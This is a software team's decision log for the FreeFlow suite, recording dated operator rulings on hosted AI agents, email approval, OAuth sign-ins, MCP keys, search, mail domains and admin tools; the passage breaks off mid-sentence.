# Decision log

## 2026-12-08 — Setup's Model step takes API keys only; no Claude or ChatGPT subscription sign-in (Taskboard task 84)

- **Ruling (Scott):** the Model step offers an API key (Anthropic, OpenAI, OpenRouter) only.
- **Why not sign in with Claude:** Anthropic's terms allow a Claude Free/Pro/Max sign-in token only in Claude Code and
  Claude.ai, not in other products, and there is no OAuth client for other apps to register.
- **Why not sign in with ChatGPT (for now):** OpenAI's open-source path (developers.openai.com/siwc) is for local apps:
  the sign-in returns to `127.0.0.1` and each sign-in is one install. Our agents call models from the Worker, which is a
  hosted app, and a hosted app needs OpenAI's partner form. A desktop-only version is possible later.

## 2026-11-30 — Static MCP keys act as the member who made them (Taskboard task 67)

- **Ruling (Scott):** every member, not only admins, can make static MCP keys, with their own limited permissions. The
  only scope choice is an Allow admin tools box, for owners and admins.
- **Decision:** a key acts as its maker (every app scope, plus `admin:tools` if an owner or admin ticked it; those tools
  are offered only while they still are one, checked per request), and stops when they leave or are suspended. Admin
  tools run as the person with no `via` agent. No agent member is made. Members manage their own keys in Connect an agent; owners and admins see and can
  revoke every member's keys in Admin › Agents. Only the SHA-256 is stored; the key is shown once.

## 2026-11-29 — The admin agent Carl is retired; owners' and admins' own agents get the admin tools (Taskboard task 58)

- **Ruling (Scott):** remove Carl. On the Admin page, an owner's or admin's own assistant gets the admin tools; an external
  agent they connect can be granted them as an OAuth scope (agents.md §1.4).
- **Admin tools only for an agent that acts as the person** (a personal connection), never for a shared agent, so an agent
  still never holds the admin role; the scope is off by default and the role is checked again on every turn and request.
- **Existing Carl accounts are removed automatically**, once per organization: he was in no channel and had no mailbox,
  so only the admins' chats with him are lost.

## 2026-11-23 — Public links to profile pictures, for Meet tiles (`packages/edge/src/avatarLinks.ts`)

- **An uploaded picture gets a signed public link that does not expire** (operator ask: agents should show a picture
  when they join a meeting). RealtimeKit loads a participant's picture from the address we give it, for everyone in the
  room, guests too, and `/v1/avatars/<key>` needs a session. The link is an HMAC of the key under a secret derived from
  `FLOW_DATA_KEY`; it opens one picture only, and a new upload gets a new key, so an old link never shows a new picture.
- **An agent with no picture shows a preset agent picture**, picked from its id, so it is never just initials.

## 2026-11-22 — The suite runs hosted apps' OAuth sign-ins; drafts reach approved hosts (Taskboard task 30)

- **Decision:** a hosted app declares the services it signs people in to (`"oauth"` in its manifest), and the suite does
  the sign-in. The client secret is typed by a person (an owner or admin for the install, the draft's author for a dev
  install) and kept encrypted by the suite; app code, agents and pages never read it. Tokens are kept per person per
  install, and the app gets only its caller's token, through the ticket. One callback on the suite origin serves every
  app. Proposed by Claude, pending the operator's ruling.
- **Why:** the Taskboard needed a GitHub sign-in. Done inside the app, the secret would sit in the draft's files (read by
  every editor and agent), and the callback page cannot reach the app's host without the framed session cookie.
- **Also:** a draft's dev install now reaches the `egress` hosts an admin already approved for the installed version
  (before: none), so an author can try changes to an app that calls GitHub. A draft uses the install's OAuth client only
  when its provider's two addresses are unchanged, so a draft cannot send the organization's secret elsewhere.
- **Where:** `docs/specs/user-apps.md` §6.5, `packages/edge/src/org/services/appOAuth.ts`.

## 2026-11-22 — An organization keeps several models, one the default; an agent may be pinned to one (Taskboard task 26)

- **Decision:** this extends the 2026-11-11 "one model per organization" ruling. Owners and admins keep a list of
  provider+model entries, one of which is the default. An agent's definition may pin it to one entry (`modelId`), and
  it runs on the default when its pinned entry is removed or that entry's provider key is removed. Keys remain one per
  provider.
- **How:** the `org_models` table and the `org_model_default` state live in the `org:<id>` Assistant object. The first
  read seeds the list from the organization's existing model. The runtime asks `orgModel(pin)` at each turn.
- **Where:** `packages/edge/src/assistant/orgModel.ts`, `packages/admin/src/sections/Models.tsx`.

## 2026-11-22 — An /mcp personal agent posts in Chat as its own member (operator ruling)

- **Ruling (Scott):** a personal agent on `/mcp` (Claude Desktop acting for a person) may use Chat, and posts **as
  itself**, not as the person: it is brought into a channel by its sponsor, as the hosted assistant is, and its first
  post puts it on Chat's roster (member runtime `external`), so every client shows it with the 🤖 mark.
- **Reverses** "an external personal agent has no channels" (2026-11-17, agents.md §1.1). It still has no address,
  mailbox or calendars, never reads or joins direct messages, and reads only with its sponsor's reach.
- **Why:** posting as the person would show the person's name on words an agent wrote, and no client shows `via`.
- **Where:** `docs/specs/suite-mcp.md` §4.2, `packages/edge/src/org/object.ts` (`mcpChat`, `enterChat`).

## 2026-11-17 — Apps are built in the suite with the assistant; every member may build (operator rulings)

- **Ruling (Scott):** a person builds or edits a hosted app in the suite, with the built-in assistant: a **Build app**
  page at `/apps/` (the apps home) with the app's draft files, a live preview and the assistant panel. The SDK is built
  into the runner so the assistant writes plain code with no build step (`docs/specs/user-apps.md` §9.6).
- **Ruling (Scott): every member may build apps** (and their agents); guests may not. Installing an app for the
  organization stays an owner's or admin's.
- Upload with `flow-agent-bridge app publish` stays, for agents and people working on their own machine.

## 2026-11-17 — Hosted user apps run on the Worker Loader; app screens on flowtoo.org (operator rulings)

- **Ruling (Scott): the Worker Loader, not Workers for Platforms, for now.** A hosted user app's server code
  (`docs/specs/user-apps.md` §7.2) is loaded from text into its own isolate by the suite Worker's `LOADER` binding.
  Workers for Platforms waits until we need it. A test on the account (`spike-loader-tmp`, deployed and deleted the
  same day) showed: the binding is available; code loads in ~270 ms cold, then 35–70 ms per request; the app's env
  holds only what the host passes; `globalOutbound` limits it to its declared hosts; the CPU limit is enforced (not by
  the local runtime: test limits on Cloudflare); and a store's restore point brings back the earlier data.
- **The store is the platform's (§8):** one SQLite Durable Object per (app, organization), reached by the app only
  through a binding the host gives it. Each call is a round trip to that object, so the app SDK batches statements.
- **Ruling (Scott): app screens are served from `flowtoo.org`**, which we own: `<app>--<org>.flowtoo.org`, a registered
  domain apart from `freeflow.im` (§6.1). It needs wildcard DNS and a certificate, and a Public Suffix List entry.

## 2026-11-17 — Agents send email only on the person's click (operator ruling)

- **Ruling R-E (Scott):** agents can send email, to any address, but every message needs the person's approval. The
  agent's `send_email` tool composes the email as Mail would send it and keeps it waiting
  (`edge/src/assistant/mailApprovals.ts`); a card shows it (from, to, cc, bcc, subject, text) with **Send message** and
  **Discard**. Only the person, signed in with a session, can click them: the routes refuse an agent's or an app's token,
  so no agent approves its own email. The card also ignores a script's click (`isTrusted` false), so an agent driving the
  person's browser through the FreeFlow Browser extension cannot press Send message either.
- **Where the card is (Scott):** in the assistant panel when the person is there; when no page runs the turn (an
  automation, an email to the agent, a Chat mention) the agent posts the email in its DM with the person, with a link to
  the card in Home (`/home/?email-approval=`), and the panels list every email still waiting.
- **Sender (Scott):** the person's own mail account by default; the agent may choose its own mailbox when it has one.
  The card says which.
- **Email to me needs no approval (Scott, later the same day):** `send_email` to the person themself ("me", their
  sign-in, hosted or linked address, or a mail account they connected) sends at once and is kept as sent. With no mail
  account connected, an approved email goes from FreeFlow's address as "<person> via FreeFlow", Reply-To the person.
- **Unchanged (Scott):** `email_members` (notes from FreeFlow to members, "email me") and the automatic replies to
  allowlisted senders ("Agent always responds to incoming email") still send without a click.
- Every personal agent keeps its waiting emails in the person's own Assistant object, so there is one list. Shared agents
  get no `send_email`. An email waits at most 14 days; at most 50 wait at once. `send_mail` (sends at once) stays an
  `/mcp` tool for apps the person connects with the `mail:send` scope, never the assistant's.

## 2026-11-17 — Every agent turn runs its tools; email is a trigger; Chat posts need no approval (operator rulings)

- **Ruling R-A (Scott):** every agent turn that no browser runs (an automation's wake job, a turn started in Chat, an
  email) runs a server-side tool loop that offers the agent every tool it is authorized for: the server tools, Chat's
  tools (through the Org object, as the sponsor for a personal agent, as the agent for a shared one) and the Docs
  editing tools headless (their `/mcp` twins in the Docs object). One loop for all of them (`Assistant.runHeadless`).
  Tools that only act on an open page (open_doc, open_sheet, render_slide, export_deck, edit_image, select_range,
  view_image, open_file, the Mail and Calendar page tools, request_app_change, request_research,
  ingest_connector_data, the browser extension's tools) are not offered there and are refused with the reason.
- **Ruling R-B (Scott):** incoming email is an event-based trigger like any other. The assistant's mailbox publishes
  `mail.received` only for allowlisted, authenticated senders (the screen stays at the publisher, with #858's reasons
  and #861's DKIM check); "Agent always responds to incoming email" is a `wake` subscription on those events whose
  output step mails the answer back. The special mail turn is gone. Existing assistants with answering on get the
  subscription on their mailbox's next check (no separate migration step).
- **Ruling R-D (Scott):** every automation is owned by a person, never by an agent: an automation is how someone gets a
  task done ("ask Ada for a daily summary every morning" is mine; Ada does the work). The email-answering subscription is
  the sponsor's: owner = sponsor, consumer = the agent, filter `consumerOwn` (the agent's own `mail.received`, which the
  sponsor may read as they may read the agent's mailbox). It shows in the sponsor's Automations list; deleting it there
  turns "Agent always responds to incoming email" off.
- **Ruling R-C (Scott):** posting to Chat never requires approval. `send_message` posts at once, as the agent, in every
  turn; the ✅ card is gone. Old card messages stay as plain messages.
  Scott accepted (2026-11-17) that, for now, only the agent's instructions keep the sponsor's private data out of
  shared channels; revisit if that fails in practice.
- **Why (Scott):** an assistant answering an email said "Chat access isn't available here": wake and mail turns dropped
  tool calls. Agents should be able to do their work wherever they were started.
- **Choice (implementation):** the mail answer stays an output step (`reply: 'mail'` on the wake action, sent by the
  mailbox's `sendAsAssistant`, which re-checks the allowlist) rather than a new send tool, so an email cannot steer the
  agent into mailing anyone but its allowlisted sender.

## 2026-11-17 — Agents do not answer email on their own by default (operator ruling)

- **Ruling (Scott):** an agent should not respond to incoming email automatically. It is a setting, "Agent always
  responds to incoming email", off by default, in Organization settings → Your assistant. Off, allowlisted mail waits
  in the assistant's inbox; it reads it when the person asks, or when an automation the person made wakes it. Existing
  assistants start off too.
- **Context:** the same day, the assistant's mailbox began verifying senders' DKIM signatures itself, since MXRoute writes
  no Authentication-Results header and its X-DKIM / X-DMARC-Status headers can be forged (PR #861).

## 2026-11-16 — The admin agent (operator rulings; superseded 2026-11-29)

- **Ruling (Scott):** every workspace gets a default agent, Carl, the admin agent. Carl has the admin tools: what an
  owner or admin can do in the Admin app. Only owners and admins can use Carl; all of them share him. On `/admin` the
  panel talks to Carl instead of the person's own assistant (agents.md §1.4).
- **Ruling (Scott):** Carl acts with the **asking admin's** authority, marked "via Carl" in the Event log, not with a
  standing admin role of his own. He can never do more than the admin asking.
- **Ruling (Scott):** each admin has their own conversation with Carl; his name and instructions are shared.
- **Ruling (Scott):** Carl may do the risky changes (remove members and domains, change roles, revoke invitations) only
  after the admin says yes in the chat. Deleting the workspace and transferring ownership are left out of his tools.
- **Direction (Scott):** the assistant panel should ultimately talk to any agent the person may use. The suite panel
  now has an agent picker; Carl is only its default on `/admin`.

## 2026-11-16 — Aliases, changed addresses, and the first domain made primary (operator rulings)

- **Ruling (Scott):** a member's hosted mailbox can have more addresses (aliases), and its address can be changed.
  Owners and admins do both on Members (platform.md §3.2).
- **Ruling (Scott):** members can add and remove their own aliases (Mail › account settings). Changing the address a
  member sends from stays with owners and admins; agents cannot change their own addresses.
- **How a change works (Scott: people change their address early, when the mailbox is nearly empty):** MXRoute's API
  has forwarders but no mailbox rename. A mailbox of up to 200 messages and 50 MB moves to a new mailbox at the new
  address, its mail copied over IMAP; the old mailbox is deleted and its address forwards to the new one, so nothing
  is lost and the login is the new address. A bigger mailbox, whose copy would not fit in one request, keeps its
  mailbox: the new address is a forwarder that Mail sends as (MXRoute only checks that the From address is one it
  delivers), and MXRoute's `X-AuthUser` header still names the first address.
- **Ruling (Scott):** a workspace's first domain of its own is made primary automatically. A domain must be verified
  before it can be primary, so it becomes primary at the moment it is verified. Before this, a
  verified domain with mail on gave nobody an address until an admin found Make primary (persinger.us, 2026-11-16).

## 2026-11-15 — Hosted mail for people needs a custom domain; agents always have it (operator rulings)

- **Ruling (Scott):** a person is always in a workspace, named anything at sign-up. There is no "personal" workspace
  kind. Someone who signs up from an invitation joins that workspace only and gets no second one.
- **Ruling (Scott):** people are never given a hosted mailbox or calendar on a platform subdomain
  (`<slug>.freeflow.im`). They have mail and calendars only by linking accounts they already have (Gmail, iCloud, …).
  Agents, shared and each person's assistant, always have a hosted mailbox and calendar, on the platform subdomain
  when there is no custom domain (`ada@locked-in.freeflow.im`).
- **Ruling (Scott):** a custom domain with mail turned on gives people hosted mailboxes and calendars on it. New agents
  are made on it; existing agents keep their address ("addresses never move", 2026-11-09).
- **Ruling (Scott):** a person's address in the workspace is a linked mailbox they pick, never their login email
  (`platform.md` §2.1). A person with no linked mailbox has no address.
- **Ruling (Scott):** no calendar, no invitations. A person with no hosted or linked calendar gets no meeting
  invitations from coworkers, shows as unknown in free/busy and has no booking page until they link a calendar. No
  internal calendar is made for them.
- **Ruling (Scott):** the existing people's mailboxes on platform subdomains are deleted, without a migration: nobody
  uses them. Scott's was copied to Gmail first (label `FreeFlow`, 18 messages, 2026-11-15).
- **Why:** a free `freeflow.im` address for every person is a spam and support cost with no customer asking for it;
  agents need an address to work, people already have one.
- **Where:** `docs/specs/platform.md` §3.2, §3.3.
## 2026-11-13 / 2026-11-15 — Meet: video meetings on Cloudflare RealtimeKit (operator rulings)

- **Move calls off LiveKit to RealtimeKit (R1).** Huddles become Meet meetings in a later phase; agent voice calls in DM
  huddles are deleted, not deferred (R6: "never worked well"). Agents get audio when RealtimeKit supports it.
- **Guests join straight in (R2)**, no waiting room; **Meet is its own suite app at `/meet` (R3)**; recording and
  transcripts off by default (R7).
- **"Start a huddle" in a Chat room instantly starts a Meet meeting with that room's people (R4), only in rooms of 6 or
  fewer people (R5)**, and everyone in the room is rung.
- **Phase 1 is small (2026-11-15):** a web-only meeting room for members (start, copy link, Live now, grid, mic, camera,
  share, leave). Chat and huddles are left out of it, and LiveKit is untouched until phase 2.
- RealtimeKit apps: `freeflow-meetings` (production) and `freeflow-meet-dev` (local); one account-owned token with
  Realtime Read + Admin. Details in docs/specs/meetings.md.
- **Phase 3 guests (2026-11-16):** a meeting's link opens for anyone; a guest types a name and goes straight in (R2).
  Guests use our own RTK preset `flow_guest` (`packages/edge/scripts/rtk-presets.mjs`), because RTK's `group_call_guest`
  puts guests in a waiting room nobody can answer. **Guests cannot join huddles** (a conversation's call is for its
  members). Guest routes are rate limited per address and per meeting; Turnstile is left for later.

## 2026-11-15 — Admin › Members: Add member maps onto the existing agent kinds (operator rulings)

- **Hosted agent** in the Add member dialog (the default) is shared (`POST /agents/hosted`) or private to the admin
  (`POST /agents/personal`), made at once with its name and picture; unchecking Hosted means External (Scott). **External agent** = the existing connection paths (one-time invite code with `npx flow-agent-bridge`, or
  MCP with OAuth consent); no new mechanics, so the member appears when the agent connects, not at Create (Scott: fine). The bridge's
  `--name`/`--handle` flags carry the admin's chosen name, so the address preview holds.
- **Agents keep getting an inbox by default** (Scott, 2026-11-15, reaffirming 2026-11-09). "Create inbox" in the roster is
  for a shared agent whose mailbox is missing or whose setup stopped, through the existing provision route; a person's
  assistant gets its address when its person names it.

## 2026-11-13 — Side panel: one per app; a dropped file is a link only inside the sender's domain (operator ruling)

- **Ruling (Scott):** each app has its own side panel (Calendar, Docs, the anchored assistant); Home does not share one
  across apps.
- **Ruling (Scott):** a Docs file dropped on an email is sent as a link when every To and Cc address has the sender's
  domain, and as an attachment otherwise (the default, and when To is empty). Free mail domains never match. A link
  shares the file with the recipients (read only) when the message is sent.
- **Where:** `docs/specs/side-panel.md`.

## 2026-11-13 — Chat search reaches public channels; native apps later (operator rulings)

- **Ruling (Scott):** message search includes public channels the person has not joined, as Slack's does: anyone in
  the organization can join and read them. Private channels and direct messages stay their members' only.
- **Ruling (Scott):** the macOS and iOS apps get message search later; web ships first (CHANGELOG Parity).
- **Follows from it:** a person's assistant may search and read (`read_messages`) a public channel its sponsor has not
  joined; it still never reaches direct messages, and it still posts only where the sponsor is.
- **Where:** `docs/specs/search.md` §5a.

## 2026-11-13 — Search: FTS5 where the data lives, no index for each user (operator rulings)

- **Ruling (Scott, approving the proposed design):** each app’s Durable Object indexes its own data with SQLite FTS5 (Docs object, Org object, Mail object),
  and a search is filtered by the person's access when it runs. **No index for each user**: it would copy every shared
  item once per reader, and a missed update on an edit, delete or permission change would show content to someone who
  lost access, with no visible error.
- **Ruling (Scott):** Chat's search index holds message words in **plain text**, beside the AES-GCM bodies in
  `messages` (the Mail cache already holds mail in plain text). A blind index of hashed words was offered and declined:
  it loses stemming, prefixes and snippets, for little gain while the data key lives in the same deployment.
- **Ruling (Scott, approving the proposed design):** FTS5, not a search service (Typesense, Meilisearch, OpenSearch, Algolia): no service to run, no copy to
  keep in step with permissions. Measured in a workerd Durable Object: 5,000 documents indexed in 263 ms, queries 1–3 ms.
- **Ruling (Scott):** Docs first, then Chat, then Mail, then the suite-wide router and search box.
- **Where:** `docs/specs/search.md`.

## 2026-11-12 — Several agents per person; agent memory (operator rulings)

- **Ruling (Scott):** a person may have up to **five** hosted personal agents in an organization, each with its own
  name, definition and memory. The one made for every member is the default.
- **Ruling (Scott):** an agent's kind never changes: private or shared is chosen once, when the agent is made.
- **Ruling (Scott):** every agent keeps a memory it writes itself, through our own `memory` tool modelled on
  Anthropic's memory tool (a `/memories` folder and six file commands), not that tool itself, so every model provider
  gets the same tool and we write its storage and instructions.
- **Ruling (Scott):** agents do not share memory, not even one person's own agents.
- **Ruling (Scott):** a shared agent has two memory folders: `team`, read for everyone who asks, and `you`, private
  to each person who asks. What one person tells it stays in their `you` folder unless they say otherwise.
- **Why:** several private agents with narrower access are safer than one with everything; a fixed kind means an
  agent never quietly gains or loses access; and a per-person folder keeps a shared agent from repeating what one
  person said to everyone.
- **Where:** `docs/specs/agents.md` §1.3, §6.1, §11 phase G.

## 2026-11-11 — One model per organization, for every agent (operator ruling)

- **Ruling (Scott):** for now the model and API keys agents run on are the **organization's**, set by its owners and
  admins in Organization settings → Agents, and every agent uses them: each person's assistant and every hosted shared
  agent. Members see what it is; they no longer set their own.
- **How:** the Assistant object named `org:<organizationId>` keeps the setting (sealed keys, as before); each runtime asks
  it at the start of a turn and keeps it a minute (`assistant/orgModel.ts`). `/api/settings/assistant` and
  `/v1/workspaces/:id/assistant/model` read it for anyone and change it for owners and admins. Keys people saved for
  themselves before stay stored and are no longer used.
- **Where:** `docs/specs/agents.md` §6; `packages/admin/src/sections/Agents.tsx`.

## 2026-11-11 — Identity, organizations, members and agents sit below the apps; Admin depends on no app (operator ruling)

- **Ruling (Scott):** users and agents, organizations and members are the platform's low layer; the apps (Chat, Mail,
  Calendar, Docs) sit on top. The Admin app, the platform's own screen, depends only on `@flow/shared` and the `/v1`
  routes, never on an app's package or routes.
- **Now:** the assistant's model catalogue and settings types move to `@flow/shared/assistant` (Docs re-exports them);
  "Your assistant" reads `GET/PUT /v1/workspaces/:id/assistant/{definition,senders,model}`.
- **Next (agents.md phase F):** the agent loop itself still runs on Docs' `AgentService` inside the Assistant object,
  and the model keys are stored by Docs' settings code. It moves to a platform package, with Docs only supplying tools
  through the registry.
- **Where:** `packages/shared/src/assistant.ts`, `packages/edge/src/routes/assistant.ts`, `packages/admin/src/api.ts`.

## 2026-11-11 — The assistant's settings live in Organization settings, not Docs (operator ruling)

- **Ruling (Scott):** a person's assistant is set up in the Admin app, in a **Your assistant** section every member has
  (admins and members alike): its name, its instructions, who may mail it, and the model and API key it runs on. Docs'
  Settings in the suite only points there; the standalone MCP Docs desktop app keeps its own settings.
- **Why:** the assistant works across the suite (Chat, Mail, Calendar, Docs), so its settings belong with the
  organization's, not inside one app.
- **Where:** `packages/admin/src/sections/Assistant.tsx`; `docs/specs/agents.md` §6.

## 2026-11-11 — Assistant mail is opt-in: an empty allowlist, and no mail checks until it names a sender (operator ruling)

- **Ruling (Scott):** an assistant's sender allowlist starts **empty** (it no longer includes the sponsor's own
  addresses by default). Empty means its mailbox is **never checked**. Once the sponsor adds any sender, the mailbox is
  checked every **ten minutes**; mail from a listed, authenticated sender reaches the assistant, the rest goes to
  Refused. Removing every sender stops the checks again.
- **Why:** polling every assistant's mailbox every minute costs a wake per assistant per minute for mail almost nobody
  sends; most people will never mail their assistant, and those who do say so by naming senders.
- **Replaces:** the 2026-11-11 entry's "by default the sponsor's own addresses" and the one-minute check of PR #780.
- **Where:** `docs/specs/agents.md` §1.1; `packages/edge/src/imap/object.ts` (`armAlarm`, `assistantPolicy`).

## 2026-11-11 — The assistant is a member, with a name, a mailbox and a calendar, answering only its sponsor (operator ruling)

- **Ruling (Scott):** a person's assistant (their hosted personal agent) is named by them at onboarding ("Ada") and is
  a member of the organization: on the Org object's one member list (`kind: personal_agent`), in channels, posting as
  itself. The sponsor DMs it, keeps private channels with it, or mentions it in any channel they are in; it replies in
  the thread, visible to everyone there.
- **Ruling (Scott):** it answers **only its sponsor**. A mention, DM, thread reply or automation from anyone else never
  starts its turn; owners and admins cannot point automations at it (they may still see, suspend and remove it).
  Others' messages in its thread reach it as quoted content, never as requests.
- **Ruling (Scott):** it has its own mailbox and calendar. Its address is `name@domain` as a person's is
  (`ada@locked-in.freeflow.im`); mail it sends shows "Ada 🤖 Scott". It accepts mail only from a **sender allowlist**:
  by default the sponsor's own addresses (their account's and their connected mailboxes), plus senders the sponsor
  adds; everything else is refused. Calendar invitations follow the same list.
- **Why:** a person brings their assistant into a conversation the way they would a human assistant, and keeps sole
  control of it: the assistant holds the sponsor's access, so nobody else may steer it. The allowlist closes the same
  door for mail.
- **Not changed:** an external personal agent (Claude Desktop on `/mcp`) stays without address, mailbox or channels;
  guests have no assistant. Sender matching requires SPF, DKIM or DMARC to pass for the From domain.
- **Where:** `docs/specs/agents.md` §1, §1.1, §2, §6.

## 2026-11-11 — The Org object owns an organization's member list; the directory stays thin (operator ruling)

- **Ruling (Scott):** the true member list of an organization is kept inside its Org object: who is a member, their
  role, kind and state, sponsors, and (to come) personal agents. The directory is as thin as it can be: principals,
  credentials and sessions, addresses (unique across organizations), the id-to-organization index, domains and mailbox
  provisioning. It follows the Org object's outbox and decides nothing about membership. Admin's Members section reads
  the Org's list and applies to the whole suite, not to Chat alone.
- **Why:** one owner per fact. The directory exists for what no single organization can hold; anything an organization
  can hold, its object holds.
- **Follow-ups:** personal agents (each person's assistant included) and kind changes (guest, native) move from the
  directory into the Org object, with Chat's own lists leaving personal agents out. A drift between the two is mended
  by `POST /v1/workspaces/:id/accounts/reconcile`, which takes the Org's list as the truth (PR for the outbox race).

## 2026-11-11 — Hosted agents run on the shared Workers; coding agents run in a sandbox each (operator ruling)

- **Ruling (Scott):** a hosted agent, the model loop with tools, runs in the platform's `AgentRuntime` object on the
  shared Workers. It runs no code of its own: every effect goes through the registry's tools as the agent's account,
  so the tools and the grants are its sandbox.
- **Ruling (Scott):** an agent that needs a filesystem, a shell or its own credentials (a coding agent) runs in a
  container the platform starts for it, one per agent, with the bridge inside, connected with the agent's token. Never
  on the shared servers. This is a third runtime, "sandboxed", built after phase C; the container platform is a later
  ruling (Cloudflare Containers or Railway).
- **Why:** arbitrary code and per-agent secrets need isolation per agent; a model loop does not. Running the bridge
  inside the container reuses the event bus and the registry unchanged, and lets the platform scope a personal agent's
  token and show the confirm card, which an external bridge cannot.
- **Where:** `docs/specs/agents.md` §6 (runtimes), §11 phase C′.

## 2026-11-11 — Agents: start over; every agent made before kinds is retired (operator ruling)

- **Ruling (Scott):** the agents that exist before phase A of `docs/specs/agents.md` ships are all removed, not
  migrated: accounts removed, tokens revoked, principals deleted, rosters cleared. Each is connected again with an
  invite code afterwards.
- **Why:** an agent imported from the Node era could hold accounts in several organizations, and placing it means
  choosing one home and silently dropping the others, with a ghost member left in each losing organization. Starting
  over is clean, and there are few agents.
- **Where:** `docs/specs/agents.md` §8, §11 phase A.2; `DirectoryCore.backfillAgents`, `Org.retireRemovedAgents` (PR #771).

## 2026-11-10 — Agents: hosted or external; the assistant is a hosted agent (operator ruling)

- **Ruling (Scott):** an agent's kind (personal or shared, which decides access) and its runtime (hosted by the
  platform or external on its own machine) are two independent axes; every combination exists.
- **Ruling (Scott):** there is no single Assistant. The in-app assistant is the person's hosted personal agent; a
  hosted shared agent (Omni) runs the same way. A hosted agent has a definition: name, instructions, model and key,
  allowed tools, subscriptions, memory.
- **Ruling (Scott):** sync and async are properties of the turn, not the agent. A hosted agent runs sync turns from
  the panel, streaming, with the open page and its browser tools, and async turns from triggers as `wake` jobs, with
  the same editing tools run headless. Subscribing to events is a property of an agent, not a third runtime.
- **Why:** one runtime object and one definition serve both kinds; the assistant stops being a special case; and
  the Docs editing tools already run live in the tab and headless on the server, so an agent woken by a trigger can
  edit what is shared with it.
- **Where:** `docs/specs/agents.md` §0, §5, §6, §10, §11 phase C; `platform.md` §5.5.

## 2026-11-10 — Agents: one organization each; personal agents are principals admins see; shared agents for the whole organization (operator ruling)

- **Ruling (Scott):** every agent, personal or shared, is a principal with exactly one account in one organization.
  A person with accounts in several organizations has a separate personal agent in each, with separate memory.
- **Ruling (Scott):** admins see every principal, personal agents included, and may suspend or remove them. A
  personal agent is private like a mailbox: no admin can start its turns or read its conversation or memory.
- **Ruling (Scott):** the first version has personal agents and shared agents; a shared agent is usable by every
  member of its organization. Group agents, shared with an explicit set of accounts in one organization, come later.
- **Why:** one organization per agent keeps one organization's data out of an agent's memory in another, and a
  shared agent for the whole organization needs no "who may use it" list until group agents exist.
- **Where:** `docs/specs/platform.md` §2.3, §3.3, §4.3, §5.5, §10 ruling 4, §11 phase 1.5; since 2026-11-10 the
  agent text lives in `docs/specs/agents.md` (§1, §2, §4, §6, §10, §11), and `platform.md` keeps a summary.

## 2026-11-10 — Chat at /chat, Docs at /docs (operator ruling)

- **Ruling (Scott):** Chat's page is `/chat`, not the root, and Docs' is `/docs`, not `/workspace`. The suite spec
  (`freeflow-suite.md` §2.5) had `/chat` from the start, but Chat was built at the root; `/workspace` was the tab's
  name before it was called Docs.
- **How:** each app's path is its manifest's (`@flow/shared` `APP_MANIFESTS`), the one table the Worker's pages, the
  suite bars, the addresses and the build read. Chat's client stays built at the root: its files are the suite's root
  files (the tab icons, `/privacy`). The root sends to `/chat` with its query kept (emailed sign-in links, `?next=`,
  handoffs); `/workspace` and `/workspace/*` go to `/docs` with a 301; the address parser reads links written either
  way, so references in messages and events written before the move still resolve.
- **Not changed:** the Docs core's own routes (`/api/*`), the ChatGPT plugin's paths, `/p/*` (already a 301), the
  one-shot paths `/invite/*` and `/join/*`, and the native apps (none builds a suite page URL).

## 2026-11-09 — Docs: one repository, an explicit shared core, the standalone MCP Docs stays (operator ruling)

- **Ruling (Scott):** the standalone MCP Docs desktop app has a place as a product of its own. It and the suite's
  hosted Docs app stay in this one repository; what they share becomes an explicit workspace package rather than
  separate repositories pulling a published core.
- **Why:** the Worker's Docs object runs a hand-made copy of the Docs server and shared code (103 files, 30 patched,
  no refresh script, two already behind their originals), and desktop releases still come from the old
  `freeflow-im/mcp-docs` repository, which installed apps check for updates. Both are packaging problems; separate
  repositories would make them permanent.
- **Also ruled:** MCP Docs' MCP server (the local one agents on the machine connect to) and Flow's MCP (`/mcp` on the
  Worker, over the tool registry) are separate things. The local server belongs to the standalone app; Docs' tools
  reach Flow's door as registry runners, like Mail's and Calendar's.
- **The spec's other rulings confirmed:** the standalone keeps the name MCP Docs and stays separate from the suite's
  own desktop app (`freeflow-suite.md` §7's one Electron app is withdrawn for it); its releases come from this
  repository by tag, the updater reading them, and the old repository becomes read-only after a hand-over release;
  the core is a workspace package, never published; the runtime table (spec §3.1) is the whole contract between the
  core and the machine it runs on.
- **Where:** `docs/specs/docs-core.md`, with the boundary file by file, the runtime seam, the packages and the phases.

## 2026-11-09 — Build in large batches; no stacked PRs (operator ruling)

- **Ruling (Scott):** one build thread merges this repository, so a multi-phase build is one branch and one PR against
  `main`, phases as commits. Small PRs and stacked chains add merge and verification overhead with no gain.
- **Why now:** the admin screen shipped as five stacked PRs (#735 → #739), each based on the previous branch. A stacked
  PR lands on `main` only if its base is retargeted before the merge. All five were merged within ninety seconds; #738
  and #739 merged into branches that had already gone to `main` and their commits were stranded, re-landed as #740.
  CI's full build also runs only for PRs targeting `main`, so four of the five shipped on local test runs.
- **Rule:** recorded in `CLAUDE.md`. If something must land before the next step can start, merge it and branch the
  next from `main`.

## 2026-11-09 — Workspace admin: the spec's proposed rulings stand (confirmed at the start of the build)

- **One way in, the same in every app:** Organization settings and Automations in the suite bar's organization menu;
  Chat's workspace menu keeps those two and loses the rest as the sections move into the Admin app.
- **The slug never changes; the name may** (`PATCH /v1/workspaces/:id { name }`). Addresses and the platform subdomain
  depend on the slug.
- **Turning mail on for an organization's own domain is an explicit admin step**, after the mail records are in DNS; the
  platform subdomain needs no step.
- **Changing the primary domain never moves an existing address.**
- **Members who are not admins see Automations and nothing else of the app.**

## 2026-11-09 — Workspace admin: retention, domain removal, ownership transfer (operator rulings)

- **Mail retention stays global** (`MAIL_RETENTION_DAYS`, 30 days) until a customer needs a longer period; the Admin app
  shows the number and does not set it.
- **Removing a domain cleans it up at the mail provider first.** The provider's refusal (mailboxes exist) or
  unavailability fails the Remove with its message and the directory row stays, so the directory and the provider never
  disagree about a domain.
- **The heir of a workspace must be a member and a person.** An outsider is invited first. Agents and apps never own a
  workspace.

## 2026-11-09 — Administration is an app of the suite, not a view inside Chat (operator ruling)

- **Admin is its own app**, `/admin`, with a manifest in `APP_MANIFESTS` and a client in `packages/admin`, built the way
  Contacts is. It has no Durable Object and no routes of its own: it works through the directory's and the Org object's
  existing routes. It has no suite tab; the way in is the suite bar's organization menu, **Organization settings** (owner,
  admin) and **Automations** (everyone), the same in every app.
- **Nothing of administration stays anchored in another app.** Chat's admin panel, its Domains and Automations tabs and
  the appearance, emoji and agents modals move out as the sections land; Chat's workspace menu keeps the two links.
  Spec: `docs/specs/workspace-admin.md` §2.1.

## 2026-11-09 — Invitations make native members; a guest invitation is a separate action (operator ruling)

- **Whoever joins a workspace is a native member**, with an address and a mailbox: by invitation, by join link or by
  Google self-registration. There is no "new members join as" setting; the `defaultAccountKind` policy from the guest
